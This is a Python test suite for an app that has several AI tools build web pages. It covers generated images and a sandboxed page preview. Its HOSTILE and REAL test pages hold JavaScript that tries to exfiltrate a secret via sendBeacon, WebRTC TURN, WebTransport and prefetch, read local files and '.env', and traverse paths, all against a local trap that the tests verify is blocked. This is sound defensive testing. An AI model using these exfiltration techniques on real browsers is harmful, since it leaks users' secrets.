"""1.0: images inside automatic demands, and pages running inside Pluribus."""
import base64
import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

from pluribus.orchestration.page import find_page, page_title, with_images
from tests.fakes_ai import APPROVE, app, delivery, plan, pump
from tests.test_automatic_demands import Bench, commands

PNG = base64.b64decode("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==")
PAGE = ('<!DOCTYPE html>\n<html lang="pt-BR"><head><title>Café  especial</title></head>'
        '<body><img src="imagem-e1.png"><p id="p">parado</p></body></html>')


# ----- finding the page ------------------------------------------------------------------------------

def test_a_page_is_found_however_it_comes():
    assert find_page(PAGE) == PAGE and page_title(PAGE) == "Café especial"
    assert find_page(f"Aqui está:\n```html\n{PAGE}\n```\nEspero que goste.") == PAGE
    parts = find_page("```html\n<html><head></head><body><b>oi</b></body></html>\n```\n```css\nb{color:red}\n```\n```js\nvar a=1\n```")
    assert "<style>\nb{color:red}" in parts and parts.index("<script>") < parts.index("</body>")
    assert find_page("<!doctype html><body>cortada") == "<!doctype html><body>cortada"
    assert find_page("```html\n<h1>Só um pedaço, mas é a entrega</h1><p>texto do pedaço</p>\n```")


def test_a_text_is_not_a_page():
    assert find_page("Um post sobre café especial.") is None and find_page(None) is None
    assert find_page("Para dar destaque use a etiqueta b do HTML, assim:\n```html\n<b>oi</b>\n```\ne pronto, " + "texto " * 40) is None


def test_the_saved_page_carries_its_images():
    page = with_images(PAGE + '<img src="./imagem-x1.png"><img src="imagem-zz.png">', {"e1": PNG, "x1": PNG})
    assert page.count("data:image/png;base64,iVBOR") == 2 and "imagem-zz.png" in page


# ----- an image in an automatic demand -----------------------------------------------------------------

def _plan(maker="gemini", final="e2"):
    text = plan([("e1", maker, "Uma cafeteria de bairro ao amanhecer", [], []), ("e2", "claude", "Faça a página", [], ["e1"])],
                ["chatgpt"], final)
    data = json.loads(text.strip("`").removeprefix("json"))
    data["etapas"][0]["tipo"] = "imagem"
    return "```json\n" + json.dumps(data) + "\n```"


def _answers(first):
    plans = iter(first)

    def answer(command, prompt):
        if "Você é o CEO" in prompt:
            return next(plans)
        return APPROVE if "Rodada de discussão" in prompt else delivery(PAGE)
    return answer


def _copy_image():
    from PySide6.QtGui import QImage
    image = QImage(8, 8, QImage.Format.Format_RGB32)
    image.fill(0x336699)
    app().clipboard().setImage(image)
    pump()


def _drawing(first, image=PNG):
    """Like `_answers`, with images made by ChatGPT and Gemini (a text = why it failed)."""
    others = _answers(first)

    def answer(command, prompt):
        if "Use a sua ferramenta de gerar imagens" in prompt or "image-generator" in prompt:
            made = image.get(command, PNG) if isinstance(image, dict) else image
            if isinstance(made, str):
                raise RuntimeError(made)
            return made
        return others(command, prompt)
    return answer


def test_the_image_is_made_and_seen_without_the_user(tmp_path):
    bench = Bench(tmp_path, _drawing([_plan()]))
    bench.run("Uma página com imagem")
    assert "para ChatGPT ou Gemini, que geram a imagem sozinhos" in bench.ai.asked[0][1]
    assert "(Muse" in bench.ai.asked[0][1]
    assert commands(bench) == ["claude", "agy", "claude", "codex"]              # plan, image, page, review
    assert bench.s["stage"] == "final" and bench.s["final"]["images"] == 1 and bench.s["final"]["consensus"]
    draw, page, review = bench.ai.runners[1:]
    assert draw.draws and not page.draws and not review.draws
    for runner, (_, prompt) in zip((page, review), bench.ai.asked[2:]):
        assert [name for name, _ in runner.images] == ["imagem-e1.png"] and runner.images[0][1].startswith(b"\x89PNG")
        assert "imagem-e1.png: Uma cafeteria de bairro ao amanhecer" in prompt and "Olhe cada uma" in prompt
    shown = [said for said in bench.bridge.team_messages() if said.get("image")]
    assert len(shown) == 1 and shown[0]["from"] == "Gemini" and shown[0]["image"].startswith("image://pluribus/")
    assert bench.bridge.image_bytes(shown[0]["image"].removeprefix("image://pluribus/")) == PNG


def test_an_image_that_does_not_come_goes_to_the_user(tmp_path):
    bench = Bench(tmp_path, _drawing([_plan()], "limite do plano"))
    bench.run("Uma página com imagem")
    s = bench.s
    assert s["stage"] == "package" and s["byHand"] and s["canSkipImage"] and commands(bench) == ["claude", "agy", "codex"]
    assert "limite do plano" in s["notice"] and "Sua vez" in s["notice"] and "Downloads" in s["notice"] and not s["passOnAlone"]
    assert bench.ai.service.state("chatgpt")[0] != "failed"                     # its text answers are fine
    bench.bridge.approveAndSend(False)
    assert "ferramenta de gerar" not in app().clipboard().text()
    _copy_image()
    assert bench.s["stage"] == "final" and bench.s["final"]["images"] == 1


def test_gemini_only_knows_that_the_image_exists(tmp_path):
    bench = Bench(tmp_path, _drawing([_plan().replace('["chatgpt"]', '["gemini"]')]))
    bench.run("Uma página com imagem")
    assert commands(bench) == ["claude", "agy", "claude", "agy"] and bench.s["stage"] == "final"
    assert not bench.ai.runners[-1].images and "não consegue vê-las" in bench.ai.asked[-1][1]


def test_when_one_cannot_draw_the_other_does(tmp_path):
    bench = Bench(tmp_path, _drawing([_plan()], {"agy": "limite do Gemini"}))
    bench.run("Uma página com imagem gerada no Gemini")
    assert commands(bench) == ["claude", "agy", "codex", "claude", "codex"] and bench.s["stage"] == "final"
    assert bench.s["final"]["images"] == 1 and bench.ai.service.state("gemini")[0] != "failed"


def test_an_image_asked_of_muse_goes_by_its_app(tmp_path):
    bench = Bench(tmp_path, _drawing([_plan(maker="muse")]))
    bench.run("Uma página com imagem gerada no Muse")
    s = bench.s
    assert commands(bench) == ["claude"]
    assert s["stage"] == "package" and "Muse" in s["package"]["ia"] and s["byHand"] and s["canSkipImage"] and not s["sendsAlone"]
    assert s["passOnTo"] == "ChatGPT" and s["passOnAlone"]
    bench.bridge.approveAndSend(False)
    assert bench.s["stage"] == "waiting" and commands(bench) == ["claude"]      # the command line never gets it
    _copy_image()
    assert bench.s["stage"] == "final" and bench.s["final"]["consensus"] and bench.s["final"]["images"] == 1
    assert commands(bench) == ["claude", "claude", "codex"]                     # the rest went on by itself
    assert all(runner.images for runner in bench.ai.runners[1:])                # and saw the image


def test_the_image_can_go_to_another_ia_or_be_left_out(tmp_path):
    bench = Bench(tmp_path, _drawing([_plan()], "falhou"))
    bench.run("Uma página com imagem")
    bench.bridge.passOn()
    assert bench.s["package"]["ia"] == "Gemini" and bench.s["byHand"]
    bench.bridge.approveAndSend(False)
    bench.bridge.skipImage()
    pump()
    assert bench.s["stage"] == "final" and bench.s["final"]["images"] == 0
    assert "seguir sem esta imagem" in bench.ai.asked[3][1]


def test_plans_with_impossible_images_are_mended(tmp_path):
    bench = Bench(tmp_path, _drawing([_plan(final="e1"), _plan(maker="claude")]))
    bench.run("Uma página com imagem")
    assert commands(bench)[:3] == ["claude", "claude", "codex"]                 # the first plan ended in the image;
    assert bench.s["stage"] == "final"                                          # and Claude does not make images


def test_how_images_reach_each_program(tmp_path, monkeypatch):
    from pluribus.desktop.conversations import CODEX_DRAW, LIVE_CLAUDE, RUNNERS, _drawn_image, seeing
    pictures = (("imagem-e1.png", PNG),)
    claude = seeing(LIVE_CLAUDE, pictures)
    sent = json.loads(claude.input("olhe"))["message"]["content"]
    assert claude.arguments[1:3] == ("--input-format", "stream-json") and sent[0]["text"] == "olhe"
    assert base64.b64decode(sent[-1]["source"]["data"]) == PNG
    codex, agy = (next(r for r in RUNNERS if r.command == name) for name in ("codex", "agy"))
    assert seeing(codex, pictures).arguments[-2:] == ("--image=imagem-e1.png", "-") and seeing(codex, ()) is codex
    with pytest.raises(ValueError):
        seeing(agy, pictures)

    def off(runner):
        return {value for flag, value in zip(runner.arguments, runner.arguments[1:]) if flag == "--disable"}
    # Drawing opens only the image generator: everything else stays off.
    assert off(codex) - off(CODEX_DRAW) == {"image_generation"} and "read-only" in CODEX_DRAW.arguments

    def event(thread):
        return json.dumps({"type": "thread.started", "thread_id": thread}).encode()
    # The picture is the one of this conversation, and an odd id is not followed.
    monkeypatch.setenv("CODEX_HOME", str(tmp_path / "codex"))
    for thread in ("outra", "esta-1"):
        (tmp_path / "codex" / "generated_images" / thread).mkdir(parents=True)
    (tmp_path / "codex" / "generated_images" / "esta-1" / "call.png").write_bytes(PNG)
    assert _drawn_image("codex", event("esta-1"), tmp_path / "w", 0)[:4] == b"\x89PNG"
    assert _drawn_image("codex", event("outra"), tmp_path / "w", 0) is None
    assert _drawn_image("codex", event("../generated_images/esta-1"), tmp_path / "w", 0) is None


def test_the_canvas_shows_the_image_of_the_demand(tmp_path):
    from tests.test_window_v1 import Bench as Window
    b = Window(tmp_path)
    w = b.window
    b.ai.answer = _drawing([_plan()])
    w._start_demand("uma página com imagem")
    pump()
    w.show_page("integrate")
    w.canvas_bridge.showTalk("demanda")
    pump()

    def walk(item):
        yield item
        for child in item.childItems():
            yield from walk(child)
    pictures = [item for item in walk(w.canvas_page.rootObject()) if item.objectName() == "teamPicture" and item.isVisible()]
    assert len(pictures) == 1 and pictures[0].property("implicitWidth") > 0
    w.close()


# ----- running the page ---------------------------------------------------------------------------------

def test_the_final_page_can_run_and_be_saved(tmp_path):
    from tests.test_window_v1 import Bench as Window
    b = Window(tmp_path)
    w = b.window
    b.ai.answer = lambda command, prompt: plan([("e1", "claude", "Faça", [], [])], ["gemini"]) if "Você é o CEO" in prompt \
        else APPROVE if "Rodada" in prompt else delivery(PAGE)
    ran = []
    w.flow_bridge._context.run_page = lambda *page: ran.append(page) or ""
    w._start_demand("uma página")
    pump()
    w.show_page("flow")
    pump()
    b.click(w.flow_page, "runPageButton")
    assert ran == [("Café especial", {"index.html": PAGE}, {})] and not w.flow_bridge.state["error"]
    assert b.item(w.flow_page, "finalText").property("text") == PAGE            # and not the preview of a post
    from pluribus.desktop.page_file import save_page
    assert "salva" in save_page(str(tmp_path / "a.html"), PAGE) and (tmp_path / "a.html").read_text(encoding="utf-8") == PAGE
    assert "Não foi possível" in save_page(str(tmp_path / "nada" / "a.html"), PAGE)
    w.close()


REAL = r'''
import json, sys, tempfile, base64, threading, http.server
from pathlib import Path
from pluribus.desktop.site_preview import SitePreview, folder_site, memory_site, register
register()
from PySide6.QtWidgets import QApplication
from PySide6.QtTest import QTest
app = QApplication([])
secret = Path(tempfile.mkdtemp()) / "segredo.txt"
secret.write_text("SEGREDO")
hits = []
class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        hits.append(self.path); self.send_response(200); self.end_headers()
    def log_message(self, *a): pass
server = http.server.HTTPServer(("127.0.0.1", 0), Handler)
threading.Thread(target=server.serve_forever, daemon=True).start()
page = """<!DOCTYPE html><html><head><title>T</title></head><body><img id=i src="imagem-e1.png"><p id=p>parado</p><script>
window.r = {};
document.getElementById('p').textContent = 'rodou';
document.getElementById('i').onload = e => r.image = e.target.naturalWidth;
fetch('FILE').then(x => x.text()).then(t => r.file = t).catch(() => r.file = 'negado');
fetch('http://127.0.0.1:PORT/x').then(() => r.net = 'saiu').catch(() => r.net = 'negado');
new Image().src = 'http://127.0.0.1:PORT/imagem';
try { new WebSocket('ws://127.0.0.1:PORT/ws') } catch (e) {}
r.popup = String(window.open('http://127.0.0.1:PORT/janela'));
</script></body></html>""".replace("FILE", secret.as_uri()).replace("PORT", str(server.server_port))
root = Path(tempfile.mkdtemp())
(root / "css").mkdir()
(root / "css" / "e.css").write_text("p { color: rgb(1, 2, 3) }")
(root / ".env").write_text("SEGREDO")
(root / "sobre.html").write_text("<!DOCTYPE html><p id=p>sobre</p>")
(root / "index.html").write_text(page.replace("</head>", '<link rel=stylesheet href="css/e.css"></head>'))
(root / "imagem-e1.png").write_bytes(base64.b64decode(sys.argv[1]))
read = folder_site(root) if sys.argv[2] == "pasta" else memory_site({"index.html": page}, {"e1": base64.b64decode(sys.argv[1])})
window = SitePreview("T", read, "Salvar", lambda: "Página salva")
window.show()
def wait(ms):            # short waits: the engine reads the files from another thread, which needs Python free
    for _ in range(ms // 20): QTest.qWait(20)
loaded = []
window.page.loadFinished.connect(loaded.append)
for _ in range(500):
    if loaded: break
    wait(40)
wait(1500)
got = []
def ask(code):
    window.page.runJavaScript(code, 0, got.append); wait(700)
ask("JSON.stringify(Object.assign(r, {text: document.getElementById('p').textContent}))")
ask("location.href = 'http://127.0.0.1:%d/fora'; ''" % server.server_port)
ask("document.getElementById('p').textContent")
inside, after = json.loads(got[0]), got[2]
window.width_buttons[2].click(); wait(200)
width = window.view.width()
window.save()
status = window.status.text()
extra = []
if sys.argv[2] == "pasta":
    got.clear()
    ask("getComputedStyle(document.getElementById('p')).color")
    ask("fetch('/.env').then(x => x.text()).then(t => r.env = t).catch(() => r.env = 'negado'); ''")
    ask("fetch('/../' + encodeURIComponent('../') + 'segredo.txt').then(x => x.text()).then(t => r.up = t).catch(() => r.up = 'negado'); ''")
    ask("r.env + ' ' + r.up")
    ask("location.href = 'sobre.html'; ''")
    ask("document.getElementById('p').textContent")
    extra = [got[0], got[3], got[5]]
print("RESULTADO" + json.dumps([inside, after, hits, width, status, extra]), flush=True)
window.close(); wait(200)
import os; os._exit(0)
'''


HOSTILE = r'''
import json, os, socket, sys, threading
from pluribus.desktop.site_preview import SitePreview, memory_site, register
register()
from PySide6.QtWidgets import QApplication
from PySide6.QtTest import QTest
app = QApplication([])
address = "127.0.0.1"
if sys.argv[1] == "rede":
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        probe.connect(("192.0.2.1", 9)); address = probe.getsockname()[0]      # sends nothing: only the address of this PC in its network
    except OSError:
        pass
hits = []
tcp = socket.socket(); tcp.bind((address, 0)); tcp.listen(50); port = tcp.getsockname()[1]
udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); udp.bind((address, port))
def calls():
    while True:
        tcp.accept()[0].close(); hits.append("tcp")
def packets():
    while True:
        udp.recvfrom(2000); hits.append("udp")
for job in (calls, packets): threading.Thread(target=job, daemon=True).start()
page = """<!DOCTYPE html><html><head><link rel=preconnect href="https://WHERE"><link rel=dns-prefetch href="//WHERE">
<link rel=stylesheet href="https://WHERE/a.css"></head><body><script>
const f = document.createElement('iframe'); document.body.append(f);
window.names = [typeof RTCPeerConnection, typeof WebTransport].join();
for (const C of [window.RTCPeerConnection, f.contentWindow.RTCPeerConnection]) try {
  const c = new C({iceServers: [{urls: 'stun:WHERE'}, {urls: 'turn:WHERE?transport=tcp', username: 'segredo', credential: 'x'}]});
  c.createDataChannel('x'); c.createOffer().then(o => c.setLocalDescription(o)) } catch (e) {}
const go = 'try { new WebTransport("https://WHERE/") } catch (e) {}';
new Worker(URL.createObjectURL(new Blob([go]))); try { f.contentWindow.eval(go) } catch (e) {}
for (const rel of ['preconnect', 'prefetch', 'preload', 'modulepreload']) { const l = document.createElement('link');
  l.rel = rel; l.as = 'script'; l.href = 'https://WHERE/' + rel; document.head.append(l) }
navigator.sendBeacon('https://WHERE/b', 'segredo');
</script></body></html>""".replace("WHERE", f"{address}:{port}")
window = SitePreview("T", memory_site({"index.html": page}, {}), "Salvar", lambda: "")
window.show()
for _ in range(350): QTest.qWait(20)
got = []
window.page.runJavaScript("window.names", 0, got.append)
for _ in range(30): QTest.qWait(20)
quiet = list(hits)
socket.create_connection((address, port)).close()           # the trap itself works
for _ in range(20): QTest.qWait(20)
print("RESULTADO" + json.dumps([address, quiet, len(hits) - len(quiet), got]))
sys.stdout.flush(); os._exit(0)
'''


def _in_its_own_process(tmp_path, code, *arguments):
    environment = {**os.environ, "QT_QPA_PLATFORM": "offscreen", "PYTHONPATH": str(Path(__file__).parents[1] / "src")}
    if sys.platform != "win32":
        environment |= {"QTWEBENGINE_DISABLE_SANDBOX": "1", "QTWEBENGINE_CHROMIUM_FLAGS": "--disable-gpu --no-sandbox"}
    done = subprocess.run([sys.executable, "-c", code, *arguments], capture_output=True, text=True,
                          encoding="utf-8", errors="replace", env=environment, timeout=90, cwd=tmp_path)
    line = next((x for x in done.stdout.splitlines() if x.startswith("RESULTADO")), None)
    assert line, done.stderr[-3000:]
    return json.loads(line.removeprefix("RESULTADO"))


@pytest.mark.parametrize("where", ["rede", "este PC"])
def test_a_hostile_page_has_no_way_out(tmp_path, where):
    """Connections that are not requests (preconnect, WebRTC, WebTransport) carried data out with the internet off."""
    _address, quiet, trap, names = _in_its_own_process(tmp_path, HOSTILE, where)
    assert quiet == [] and trap == 1 and names == ["undefined,undefined"]


def test_the_internet_of_a_page_never_reaches_the_house():
    from pluribus.desktop.site_preview import _of_the_house
    for host in ("127.0.0.1", "192.168.0.1", "10.1.2.3", "172.16.0.9", "169.254.169.254", "[::1]", "fe80::1", "localhost",
                 "roteador", "impressora.local", "x.localhost", "0.0.0.0", ""):
        assert _of_the_house(host), host
    for host in ("fonts.googleapis.com", "8.8.8.8", "cdn.jsdelivr.net"):
        assert not _of_the_house(host), host


@pytest.mark.parametrize("source", ["entrega", "pasta"])
def test_a_real_page_runs_isolated(tmp_path, source):
    """With the real web engine, in a process of its own (its address must be registered before Qt starts)."""
    inside, after, hits, width, status, extra = _in_its_own_process(tmp_path, REAL, base64.b64encode(PNG).decode(), source)
    assert inside["text"] == "rodou" and inside["image"] == 1            # the page and the image of the demand work
    assert inside["file"] == "negado" and inside["net"] == "negado" and inside["popup"] == "null"
    assert hits == [] and after == "rodou"                               # nothing left, and it did not go elsewhere
    assert width == 390 and status == "Página salva"
    if source == "pasta":                                                # several files, links between pages, nothing hidden
        assert extra == ["rgb(1, 2, 3)", "negado negado", "sobre"]


# ----- the image the user copied ------------------------------------------------------------------------

def _picture(kind="PNG", size=(64, 36)):
    from PySide6.QtCore import QBuffer, QByteArray, QIODevice
    from PySide6.QtGui import QImage
    app()
    image = QImage(*size, QImage.Format.Format_RGB32)
    image.fill(0x226644)
    data = QByteArray()
    buffer = QBuffer(data)
    buffer.open(QIODevice.OpenModeFlag.WriteOnly)
    assert image.save(buffer, kind)
    return bytes(data.data())


def _size(png):
    from PySide6.QtGui import QImage
    image = QImage.fromData(png, "PNG")
    return image.width(), image.height()


def test_every_way_an_app_copies_an_image(tmp_path):
    from PySide6.QtCore import QMimeData, QUrl
    from pluribus.desktop import copied_image as ci
    file = tmp_path / "Gemini_Generated.webp"
    file.write_bytes(_picture("WEBP"))
    ways = {}
    ways["file"] = QMimeData()
    ways["file"].setUrls([QUrl.fromLocalFile(str(file))])
    for name in ("image/webp", 'application/x-qt-windows-mime;value="JFIF"', 'application/x-qt-windows-mime;value="FileContents"'):
        ways[name] = QMimeData()
        ways[name].setData(name, _picture("JPG" if "JFIF" in name else "WEBP"))
    ways["html"] = QMimeData()
    ways["html"].setHtml(f'<div><img alt="x" src="data:image/png;base64,{base64.b64encode(_picture()).decode()}"></div>')
    for name, mime in ways.items():
        assert _size(ci.read(mime)) == (64, 36), name                 # whole, in its own proportions
    text = QMimeData()
    text.setText("só um texto")
    assert ci.read(text) is None and ci.address(text) == "" and ci.read(None) is None
    drawing = QMimeData()
    drawing.setData("image/svg+xml", b"<svg xmlns='http://www.w3.org/2000/svg'/>")
    assert ci.read(drawing) is None


def test_only_the_address_was_copied():
    import io
    from PySide6.QtCore import QMimeData
    from pluribus.desktop import copied_image as ci
    app()
    mime = QMimeData()
    mime.setHtml('<img src="https://lh3.googleusercontent.com/gg/abc=s1024&amp;x=1">')
    source = ci.address(mime)
    assert source == "https://lh3.googleusercontent.com/gg/abc=s1024&x=1" and ci.read(mime) is None
    asked = []

    class Opener:
        def open(self, request, timeout):
            asked.append(request.full_url)
            return io.BytesIO(_picture("JPG"))
    assert _size(ci.fetch(source, Opener())) == (64, 36) and asked == [source]
    for bad in ("http://lh3.googleusercontent.com/a", "https://exemplo.com/a.png", "https://googleusercontent.com.mal.com/a",
                "https://127.0.0.1/a", "file:///C:/segredo.png"):
        assert ci.fetch(bad, Opener()) is None
    assert len(asked) == 1


def test_the_copy_of_the_app_reaches_the_step_and_so_does_a_file(tmp_path):
    from PySide6.QtCore import QMimeData, QUrl
    file = tmp_path / "baixada.jpg"
    file.write_bytes(_picture("JPG", (160, 90)))
    for way in ("copy", "choose", "drop"):
        (tmp_path / way).mkdir()
        bench = Bench(tmp_path / way, _answers([_plan()]))
        bench.run("Uma página com imagem")
        bench.bridge.approveAndSend(False)
        if way == "copy":
            mime = QMimeData()
            mime.setUrls([QUrl.fromLocalFile(str(file))])
            app().clipboard().setMimeData(mime)
        elif way == "choose":
            bench.bridge._context.choose_image = lambda: str(file)
            bench.bridge.chooseImage()
        else:
            bench.bridge.takeImageFile(str(tmp_path / "nada.txt"))
            assert "não é uma imagem" in bench.s["error"] and bench.s["stage"] == "waiting"
            bench.bridge.takeImageFile(QUrl.fromLocalFile(str(file)).toString())
        pump()
        assert bench.s["stage"] == "final", way
        assert _size(bench.bridge.session.image("e1")) == (160, 90)
    bench.bridge.chooseImage()                                          # nothing chosen: nothing happens
    bench.bridge.takeImageFile(str(file))                               # one more, to the finished delivery
    assert bench.s["final"]["images"] == 2


def test_code_blocks_inside_the_delivery_do_not_cut_it():
    from pluribus.orchestration.answer import parse_answer
    text = "Assim:\n```css\nb{}\n```\ne assim:\n```js\nvar a = {\"b\": 1}\n```\nfim"
    whole = "Pronto!\n" + delivery(text) + "\nEspero que ajude."
    assert parse_answer(whole).text == text and parse_answer(whole).problem == ""
    broken = whole.replace("\nEspero que ajude.", "").replace("fim", 'o "fim" sem escape')
    assert parse_answer(broken).text.endswith('o "fim" sem escape') and "b{}" in parse_answer(broken).text
    assert parse_answer(delivery("primeira") + "\n" + delivery("segunda")).text == "segunda"
